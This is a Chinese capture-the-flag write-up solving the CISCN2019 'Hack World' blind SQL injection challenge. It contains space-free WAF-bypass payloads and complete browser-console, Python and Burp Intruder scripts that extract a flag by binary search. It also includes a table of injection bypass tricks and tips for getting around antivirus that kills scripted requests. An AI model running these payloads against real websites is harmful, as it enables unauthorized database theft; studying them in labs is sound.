---
title: "【web】 CISCN2019 华北赛区 Day2 Web1 Hack World 布尔盲注 0^(条件) 异或探针 + 无空格 WAF 绕过"
date: 2026-12-30 15:05:00
tags:
  - CTF
  - SQL注入
  - 布尔盲注
  - WAF绕过
  - 二分查找
  - XSS渠道发包
categories: CTF2-CTF-web
---

# [CISCN2019 华北赛区 Day2 Web1] Hack World — Writeup

## 一、题目信息

| 项目 | 内容 |
|---|---|
| 题目来源 | CISCN2019 华北赛区 Day2 Web1 |
| 题目名称 | Hack World |
| 平台 | CTF2（`env.ctf2.wetolink.com` 动态靶机，带倒计时） |
| 分类 | WEB / SQL注入 / **无回显盲注**、WEB / SQL注入 / **WAF绕过注入** |
| 难度 | 简单（1 分，1065 人解出） |
| 题面提示 | `All You Want Is In Table 'flag' and the column is 'flag'`；`flag{} 里为 uuid` |
| 注入参数 | POST `id`（数值型，无引号包裹） |
| 考点 | 无回显场景下自建布尔 oracle（`0^(条件)` 异或探针）→ WAF 全程无空格绕过 → 二分逐位提取 → 三法印证 |
| 工具 | 浏览器 F12 Console（页内 fetch）/ Python 标准库 / Burp Intruder |

## 二、考点判断

页面只有一个输入框。右键查看源代码，**全部 HTML 只有 14 行**：

```html
<html>
<head>
<title>Hack World</title>
</head>
<body>
<h3>All You Want Is In Table 'flag' and the column is 'flag'</h3>
<h3>Now, just give the id of passage</h3>
<form action="index.php" method="POST">
<input type="text" name="id">
<input type="submit">
</form>
</body>
</html>
```

它泄露的信息刚好够用：**表名 `flag`、列名 `flag`、注入参数是 POST 的 `id`**。后端源码是拿不到的——view-source 只能看到 PHP 执行后的输出，本题也不像 GXYCTF 那样把源码挂在 GitHub；所以 **WAF 规则只能黑盒摸**（这正是"WAF绕过注入"标签的含义）。

三个信号叠加，题型定型：**无回显 + 有 WAF + 表列名已知 → 布尔盲注**。

## 三、回显判据表（黑盒实测，本题核心资产）

不同输入给不同回显——这不是 bug，是出题人给你的**布尔判断器**：

| 输入 id | 回显 | 含义 |
|---|---|---|
| `1` | `Hello, glzjin wants a girlfriend.` | 结果=1 → **真信号** |
| `2` | `Do you want to be my girlfriend?` | 结果=2 |
| `3` | `Error Occured When Fetch Result.` | 结果=0 → **假信号** |
| `abc` | `bool(false)` | 语法/查询失败 |
| `1'` | `bool(false)` | 数值型注入，引号直接报错（无引号包裹） |
| `1 and 1=1` | `SQL Injection Checked.` | **WAF 拦截** |
| `0 or 1=1` | `SQL Injection Checked.` | **WAF 拦截** |
| `1 union select 1` | `SQL Injection Checked.` | **WAF 拦截** |
| `1^0` | `Hello, glzjin...`（=1） | **异或通道可用** |
| `1^1` | `Error Occured...`（=0） | 同上 |

> 最重要的认知转换：**盲注里没有"报错"这个概念，只有"真"和"假"**。`Error Occured When Fetch Result.` 是"假"，`Hello, glzjin` 是"真"；真正要怕的只有 `SQL Injection Checked.`（payload 不合规）和 `bool(false)`（语法写坏）。

**攻击模型成型**：`id=0^(条件)` —— 条件真 → `0^1=1` → 查 id=1 → 回显 Hello；条件假 → `0^0=0` → 查 id=0 → Error。

## 四、WAF 边界与探针构造

实测被拦：`空格`、`and`、`or`、`union select`（`/**/` 注释绕过也被拦，参照公开 writeup）。
实测能过：`select`、`from`、`ascii`、`substr`、`length`、`^`、`()`、`=`、`>`、`,`、数字。

应对就一条：**全程无空格，靠括号嵌套**。

重点前提满足条件payload：
payload = f"if(ascii(substr((select(flag)from(flag)),{i},1))>{mid},1,2)"

```
探针模板：0^(ascii(substr((select(flag)from(flag)),{位置},1))>{ASCII码})
长度探针：0^(length((select(flag)from(flag)))={N})
```

- `(select(flag)from(flag))`：括号代替空格，select 本身不拦；
- `ascii(substr(...,n,1))`：取第 n 个字符的 ASCII；
- 外层 `0^(...)`：把任意条件转成 0/1，套进"查 id=1 还是 id=0"的现成回显。

## 五、攻击流程（提取 + 验证）

1. **探长度**：`0^(length((select(flag)from(flag)))=42)` → `Hello, glzjin`（真）→ 长度 42；
2. **逐字符二分**：区间 [32,126]，每字符约 7 发收敛，42 字符共约 290 发；
3. **双重复核**：
   - 换 `=` 直等式抽验 18 个位置（1,2,3,4,5,6,9,12,13,17,18,23,27,28,33,38,41,42）→ **全部返回真**；
   - 第 43 位取值收敛到 32（越界空串），与长度 42 自洽。

## 六、实录

### 6.1 判据表实测（浏览器页内 fetch，一次 evaluate 全部拿到）

| 输入 | 回显 |
|---|---|
| `1` | `Hello, glzjin wants a girlfriend.` |
| `2` | `Do you want to be my girlfriend?` |
| `3` | `Error Occured When Fetch Result.` |
| `1'` | `bool(false)` |
| `1 and 1=1` | `SQL Injection Checked.` |
| `1 union select 1` | `SQL Injection Checked.` |
| `1^0` / `1^1` | `Hello...` / `Error...` |
| `0^(...第1字符>10)` | `Hello...`（真） |
| `0^(...第1字符>100)` | `Error...`（假，首字符是 `C`=67，夹进 (10,100]） |

### 6.2 提取过程（分段跑，每段返回已解出的片段）

| 段 | 结果 |
|---|---|
| 位置 1–12 | `CTF2{3561db7` |
| 位置 13–27 | `2-a252-43b2-a48` |
| 位置 28–42 | `d-4ac09c694bc6}` |
| 拼接 | `CTF2{3561db72-a252-43b2-a48d-4ac09c694bc6}` |

### 6.3 三法印证

| 方法 | 结果 |
|---|---|
| `>` 二分提取 42 位 | `CTF2{3561db72-a252-43b2-a48d-4ac09c694bc6}` |
| `=` 直等式抽验 18 位 | 18/18 全真 |
| `length(...)=42` 独立验证 | 真 |
| 字符串整体等值比较 `='CTF2{...}'` | `SQL Injection Checked.`（WAF 拦长字符串字面量——所以复核只能逐位做） |

## 七、完整直通命令

### 路线 A：浏览器 F12 Console（这个是速度应该是最快的）

打开靶机页面 → F12 → Console → 整段粘贴回车，约 1 分钟出结果，自带全位复核：

```js
(async () => {
  const post = async (id) => {
    const r = await fetch('/index.php', {method:'POST',
      headers:{'Content-Type':'application/x-www-form-urlencoded'},
      body:'id=' + encodeURIComponent(id)});
    return (await r.text()).includes('Hello, glzjin');
  };
  const sleep = ms => new Promise(r=>setTimeout(r,ms));
  const S = "0^(ascii(substr((select(flag)from(flag)),";

  // 1) 探长度
  let len = 0;
  for (let n = 30; n <= 50; n++) {
    if (await post("0^(length((select(flag)from(flag)))=" + n + ")")) { len = n; break; }
    await sleep(80);
  }
  console.log("长度 =", len);

  // 2) 逐字符二分
  let flag = "";
  for (let p = 1; p <= len; p++) {
    let lo = 32, hi = 126;
    while (lo < hi) {
      const mid = Math.floor((lo + hi + 1) / 2);
      (await post(S + p + ",1))>" + (mid - 1) + ")")) ? lo = mid : hi = mid - 1;
      await sleep(80);
    }
    flag += String.fromCharCode(lo);
    console.log(p, "→", flag);
  }

  // 3) 全位 = 直等式复核
  let ok = 0;
  for (let p = 1; p <= len; p++) {
    if (await post(S + p + ",1))=" + flag.charCodeAt(p - 1) + ")")) ok++;
    await sleep(80);
  }
  console.log("FLAG:", flag, "| 复核", ok + "/" + len);
})();
```

### 路线 B：Python 标准库（零依赖）

```python
import urllib.request, urllib.parse

URL = "https://pgt6syztwhvqfz7occj2pyjzca.env.ctf2.wetolink.com/index.php"  # 换成自己的靶机

def ask(cond):
    data = urllib.parse.urlencode({"id": "0^(" + cond + ")"}).encode()
    req = urllib.request.Request(URL, data=data,
        headers={"Content-Type": "application/x-www-form-urlencoded"})
    html = urllib.request.urlopen(req, timeout=20).read().decode("utf-8", "replace")
    return "Hello, glzjin" in html

S = "(select(flag)from(flag))"

leng = 0
for n in range(30, 51):
    if ask("length(%s)=%d" % (S, n)):
        leng = n; break
print("长度 =", leng)

flag = ""
for p in range(1, leng + 1):
    lo, hi = 32, 126
    while lo < hi:
        mid = (lo + hi + 1) // 2
        if ask("ascii(substr(%s,%d,1))>%d" % (S, p, mid - 1)): lo = mid
        else: hi = mid - 1
    flag += chr(lo)
    print(flag)

assert all(ask("ascii(substr(%s,%d,1))=%d" % (S, i + 1, ord(c))) for i, c in enumerate(flag))
print("验证通过，FLAG =", flag)
```

### 路线 C：Burp Intruder（不写代码）

1. 抓 `POST /index.php` 送 Intruder：`id=0^(ascii(substr((select(flag)from(flag)),§1§,1))=§2§)`
2. Attack type = **Cluster Bomb**：Set1 = 1~42，Set2 = 32~126
3. Grep - Match 填 `Hello, glzjin`，跑完按命中排序即得各位字符（约 3990 发，蛮力但可行）

## 八、踩坑 / 对照记录

1. **把 `Error Occured When Fetch Result.` 当报错**（本题实际踩到）：它是"假"信号。手输 `>100` 得到 Error，以为 payload 坏了——其实是首字符 `C`(67) 不大于 100，探针工作完全正常。对照：把数改成 `>10` 立即回 Hello。
2. **靶机子域抄错一个字母 = 平台级 404**：抄错后的地址返回的不是靶机 404，而是平台转发层的 `404 · 靶场信号走丢了 / TARGET NOT FOUND` 页面。看到这个页面先核对域名逐字符，别怀疑网络。
3. **本机脚本批量发包被 360 半路掐死**：PowerShell / Python 进程在数次请求后**静默退出**（无报错、无 ERR 日志、输出整体消失），且杀点不定。改走浏览器页内 fetch 后 290+ 发稳定跑完。判据：脚本里写好 try/catch 和落盘日志，日志"戛然而止且无 ERR 行"＝进程被杀，不是网络错误。
4. **`.ps1` 里的中文注释会让脚本 ParseError**：PS 5.1 把无 BOM 的 UTF-8 脚本当 ANSI 读，中文注释的字节流可能解码出引号字符，直接把语法结构打穿，报错位置还会指错行。脚本一律纯 ASCII。
5. **`length` 括号配平坑**：写成 `0^(length((select(flag)from(flag))=42))` 时 `=42` 被塞进了 length 的参数里，变成 `length(布尔值)` 恒等于 1，长度永远"探测为 1"。正确写法是 `length((select(flag)from(flag)))=42`——length 的右括号要紧跟子查询闭合。
6. **WAF 拦长字符串字面量**：整串等值比较 `0^((select(flag)from(flag))='CTF2{...}')` 返回 `SQL Injection Checked.`，所以**复核必须逐位做**，不能偷懒整串比。
7. **payload 里一个空格都不能有**：连 `(select(flag)from(flag))` 这种写法都要靠括号代替空格；`/**/` 注释绕空格同样被拦。
8. **sqlmap 不推荐**：默认模板过不了这个 WAF，要自写 tamper 去空格重排关键词，性价比远低于 20 行脚本。

## 九、知识点总结

### 9.1 盲注的信号模型

无回显注入的本质：**把任意 SQL 条件转成页面可观测的二元信号**。本题的转换器是现成的——查询结果按行号 1/2 显示不同文案、查无此行显示 Error：

```
0^(条件)  →  真=1 → 显示 id=1 的文案（Hello, glzjin）
          →  假=0 → 显示 id=0 的文案（Error Occured）
```

常见信号载体：页面文案差异（本题）、响应长度差异、时间延迟（`if(cond,sleep(5),0)`）、HTTP 状态码差异。能用文案差异就不要用时间盲注（快且不受网络抖动干扰）。

### 9.2 XOR 异或探针的普适性

`^` 在 MySQL 里是按位异或：`1^0=1`、`1^1=0`、`0^1=1`、`0^0=0`。当 `and`/`or` 都被 WAF 干掉时，`^` 是标准替代：

- 原理：`A^(条件)` 把"条件真假"注入到"A 是否等于原值"上；
- 变体：`1^(条件)`（真时结果=0，假时=1，注意信号方向反转）、`0^(条件)`（真=1，方向直观，推荐）；
- 兄弟写法：`case when 条件 then 1 else 0 end`（长但可读）、`if(条件,1,0)`、`~`、`!`。

### 9.3 无空格注入构造清单

| 需求 | 写法 |
|---|---|
| 子查询代替表名 | `(select(flag)from(flag))` |
| 关键词间隔 | 括号嵌套；`;`（部分场景） |
| 过滤器绕过 | 内联注释 `/*!12345select*/`（本题被拦，别的题常见） |
| 字符串 | 十六进制 `0x...`；`char()` 拼接 |
| 逗号被拦时 | `substr(x from 1 for 1)` / `limit 1 offset 1` |

### 9.4 提取复杂度：二分 vs 枚举

| 方法 | 每字符请求数 | 42 字符总计 |
|---|---|---|
| `=` 全枚举（32~126 逐个试） | ≤ 95 | ≤ 3990 |
| `>` 二分 | log2(95) ≈ 7 | ≈ 290 |

二分不是唯一解，是 13 倍提速。方向唯一（布尔盲注），手段不唯一（二分 / 枚举 / Intruder 蛮力都行）。

### 9.5 验证纪律（三法印证）

单一路径解出的 flag 必须再用独立方法复核，防"某一位差 1"：

1. `>` 二分提取（主提取）；
2. `=` 直等式抽验多位（换了比较算子 = 换了代码路径）；
3. `length()=N` 独立验证长度；
4. 收敛判据自洽：第 N+1 位取值应为空串（ascii 收敛到 32 以下异常即停）。

## 十、Flag

```
CTF2{3561db72-a252-43b2-a48d-4ac09c694bc6}
```

长度 42 = `CTF2{` + 36 位 uuid + `}`，与题面"flag{} 里为 uuid"一致。（原题年代 flag 为 `flag{...}` 格式，平台重新部署后统一为 `CTF2{uuid}`。）

## 附录 A：判据速查卡（贴在旁边照着用）

| 看到什么 | 意味着 | 下一步 |
|---|---|---|
| `Hello, glzjin wants a girlfriend.` | 真 | 二分往上抬下界 / 该位字符正确 |
| `Error Occured When Fetch Result.` | 假 | 二分往下压上界 / 换小一点的数再试 |
| `SQL Injection Checked.` | payload 违规 | 检查有没有空格、`and/or/union/**/` |
| `bool(false)` | 语法/查询失败 | 检查括号配平、引号 |
| `404 · 靶场信号走丢了` | 地址错了/靶机过期 | 核对平台页最新地址、点延长 |

## 附录 B：payload 模板

```
探长度：0^(length((select(flag)from(flag)))={N})
取字符：0^(ascii(substr((select(flag)from(flag)),{位置},1))>{ASCII})   ← 二分
复  核：0^(ascii(substr((select(flag)from(flag)),{位置},1))={ASCII})   ← 直等
```

## 附录 C：与环境搏斗记录（Windows 本机发包三连坑）

| 现象 | 根因 | 解法 |
|---|---|---|
| `powershell -File xx.ps1` 无任何输出 | 子进程被安全软件静默终止 | 当前会话内 `& .\xx.ps1` 执行 |
| 脚本含中文注释时 ParseError 报错行号错乱 | PS 5.1 按 ANSI 读无 BOM 脚本 | 脚本纯 ASCII，路径用 `$PSScriptRoot` |
| 批量 HTTP 发包数次后进程静默消失 | 360 行为查杀脚本化请求 | 浏览器页内 fetch（F12 Console）兜底，实测 290+ 发稳定 |
| 回显中文变 `ä¸Šä¼` 乱码 | IWR 按 GBK 解码 UTF-8 响应 | 落盘后按 UTF-8 重读 |
